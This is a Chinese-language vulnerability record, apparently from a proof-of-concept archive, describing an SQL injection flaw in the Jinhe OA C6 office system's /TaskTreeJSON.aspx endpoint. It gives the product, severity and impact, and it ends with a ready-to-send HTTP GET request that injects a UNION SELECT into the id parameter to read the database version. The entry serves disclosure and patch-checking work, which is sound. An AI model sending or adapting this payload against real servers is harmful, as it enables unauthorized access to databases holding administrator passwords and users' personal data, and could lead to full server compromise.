---
title: 金和OA /TaskTreeJSON.aspx SQL 注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2024-10-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9372.html
biupoc_url: https://poc.biu.life/ti/6Ty7eNz6bxUYxZnU_bP_QHtIfQRm75RxtFNv2IJYNiewRceRV8LNIcRyxb1kDMfMuuXTlp5T0tPcXMb9Gi45fiop5ui5
references: []
---

# 金和OA /TaskTreeJSON.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6Ty7eNz6bxUYxZnU_bP_QHtIfQRm75RxtFNv2IJYNiewRceRV8LNIcRyxb1kDMfMuuXTlp5T0tPcXMb9Gi45fiop5ui5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2024-10-18
- **PoC 状态**：Public

## 描述

金和OA协同办公管理系统C6软件（简称金和OA），本着简单、适用、高效的原则，贴合企事业单位的实际需求，实行通用化、标准化、智能化、人性化的产品设计，充分体现企事业单位规范管理、提高办公效率的核心思想，为用户提供一整套标准的办公自动化解决方案，以帮助企事业单位迅速建立便捷规范的办公环境。金和OA /TaskTreeJSON.aspx接口存在SQL注入漏洞，攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /C6/JHSoft.Web.DailyTaskManage/TaskTreeJSON.aspx/?id=1%27+union+all+select+null%2C%28select+@@VERSION%29%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull--+ HTTP/1.1
```

独立文件：[`pocs/2024/2024_金和oa-tasktreejson-aspx-sql-注入漏洞.http`](../../pocs/2024/2024_金和oa-tasktreejson-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9372.html
- 无
